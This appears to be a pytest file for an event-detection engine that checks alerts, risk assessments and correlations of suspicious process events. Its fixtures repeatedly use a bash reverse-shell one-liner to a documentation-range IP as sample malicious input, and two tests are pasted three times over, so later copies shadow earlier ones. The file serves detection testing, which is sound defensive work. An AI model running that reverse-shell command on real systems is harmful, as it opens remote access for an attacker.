
from detection.engine import detect_event, analyze_events


def make_event(event_id, command, timestamp, pid, uid=1000):
    return {
        "event_context": {
            "event_id": event_id
        },
        "event_timestamp": timestamp,
        "process": {
            "command": command,
            "name": "bash",
            "parent_name": "bash",
            "pid": pid,
            "uid": uid
        }
    }


def test_detect_event_returns_alert_list():
    event = make_event(
        "event-1",
        "bash -i >& /dev/tcp/192.0.2.1/4444 0>&1",
        "2026-12-02T10:00:00Z",
        1001
    )

    result = detect_event(event)

    assert isinstance(result, list)
    assert any(
        alert.get("rule_id") == "PROC001"
        for alert in result
    )


def test_analyze_events_returns_expected_structure():
    events = [
        make_event(
            "event-1",
            "bash -i >& /dev/tcp/192.0.2.1/4444 0>&1",
            "2026-12-02T10:00:00Z",
            1001
        )
    ]

    result = analyze_events(events)

    assert isinstance(result, dict)
    assert "events" in result
    assert "correlations" in result
    assert len(result["events"]) == 1


def test_analyze_events_includes_risk_assessment():
    events = [
        make_event(
            "event-1",
            "bash -i >& /dev/tcp/192.0.2.1/4444 0>&1",
            "2026-12-02T10:00:00Z",
            1001
        )
    ]

    result = analyze_events(events)
    assessment = result["events"][0]["risk_assessment"]

    assert isinstance(assessment, dict)
    assert "risk_score" in assessment
    assert "severity" in assessment
    assert "confidence" in assessment


def test_analyze_events_does_not_modify_original_events():
    event = make_event(
        "event-1",
        "bash -i >& /dev/tcp/192.0.2.1/4444 0>&1",
        "2026-12-02T10:00:00Z",
        1001
    )

    original = {
        key: dict(value) if isinstance(value, dict) else value
        for key, value in event.items()
    }

    analyze_events([event])

    assert event == original
    assert "alerts" not in event


def test_analyze_events_rejects_invalid_input():
    result = analyze_events("not a list")

    assert result == {
        "events": [],
        "correlations": []
    }


def test_analyze_events_handles_empty_list():
    result = analyze_events([])

    assert result == {
        "events": [],
        "correlations": []
    }



def test_analyze_events_generates_suspicious_event_correlation():
    events = [
        make_event(
            "event-1",
            "bash -i >& /dev/tcp/192.0.2.1/4444 0>&1",
            "2026-12-02T10:00:00Z",
            1001
        ),
        make_event(
            "event-2",
            "bash -i >& /dev/tcp/192.0.2.2/5555 0>&1",
            "2026-12-02T10:00:30Z",
            1002
        )
    ]

    result = analyze_events(events)

    assert any(
        correlation.get("correlation_id") == "CORR002"
        for correlation in result["correlations"]
    )


def test_correlation_is_assigned_only_to_involved_events():
    events = [
        make_event(
            "event-1",
            "bash -i >& /dev/tcp/192.0.2.1/4444 0>&1",
            "2026-12-02T10:00:00Z",
            1001
        ),
        make_event(
            "event-2",
            "bash -i >& /dev/tcp/192.0.2.2/5555 0>&1",
            "2026-12-02T10:00:30Z",
            1002
        ),
        make_event(
            "event-3",
            "ls -l",
            "2026-12-02T10:00:45Z",
            1003
        )
    ]

    result = analyze_events(events)

    assessments = {
        item["risk_assessment"]["event_id"]:
        item["risk_assessment"]
        for item in result["events"]
    }

    assert assessments["event-1"]["correlation_count"] == 1
    assert assessments["event-2"]["correlation_count"] == 1
    assert assessments["event-3"]["correlation_count"] == 0


def test_analyze_events_generates_suspicious_event_correlation():
    events = [
        make_event(
            "event-1",
            "bash -i >& /dev/tcp/192.0.2.1/4444 0>&1",
            "2026-12-02T10:00:00Z",
            1001
        ),
        make_event(
            "event-2",
            "bash -i >& /dev/tcp/192.0.2.2/5555 0>&1",
            "2026-12-02T10:00:30Z",
            1002
        )
    ]

    result = analyze_events(events)

    assert any(
        correlation.get("correlation_id") == "CORR002"
        for correlation in result["correlations"]
    )


def test_correlation_is_assigned_only_to_involved_events():
    events = [
        make_event(
            "event-1",
            "bash -i >& /dev/tcp/192.0.2.1/4444 0>&1",
            "2026-12-02T10:00:00Z",
            1001
        ),
        make_event(
            "event-2",
            "bash -i >& /dev/tcp/192.0.2.2/5555 0>&1",
            "2026-12-02T10:00:30Z",
            1002
        ),
        make_event(
            "event-3",
            "ls -l",
            "2026-12-02T10:00:45Z",
            1003
        )
    ]

    result = analyze_events(events)

    assessments = {
        item["risk_assessment"]["event_id"]:
        item["risk_assessment"]
        for item in result["events"]
    }

    assert assessments["event-1"]["correlation_count"] == 1
    assert assessments["event-2"]["correlation_count"] == 1
    assert assessments["event-3"]["correlation_count"] == 0
def test_analyze_events_generates_suspicious_event_correlation():
    events = [
        make_event(
            "event-1",
            "bash -i >& /dev/tcp/192.0.2.1/4444 0>&1",
            "2026-12-02T10:00:00Z",
            1001
        ),
        make_event(
            "event-2",
            "bash -i >& /dev/tcp/192.0.2.2/5555 0>&1",
            "2026-12-02T10:00:30Z",
            1002
        )
    ]

    result = analyze_events(events)

    assert any(
        correlation.get("correlation_id") == "CORR002"
        for correlation in result["correlations"]
    )
def test_correlation_is_assigned_only_to_involved_events():
    events = [
        make_event(
            "event-1",
            "bash -i >& /dev/tcp/192.0.2.1/4444 0>&1",
            "2026-12-02T10:00:00Z",
            1001
        ),
        make_event(
            "event-2",
            "bash -i >& /dev/tcp/192.0.2.2/5555 0>&1",
            "2026-12-02T10:00:30Z",
            1002
        ),
        make_event(
            "event-3",
            "ls -l",
            "2026-12-02T10:00:45Z",
            1003
        )
    ]

    result = analyze_events(events)

    assessments = {
        item["risk_assessment"]["event_id"]:
        item["risk_assessment"]
        for item in result["events"]
    }

    assert assessments["event-1"]["correlation_count"] == 1
    assert assessments["event-2"]["correlation_count"] == 1
    assert assessments["event-3"]["correlation_count"] == 0
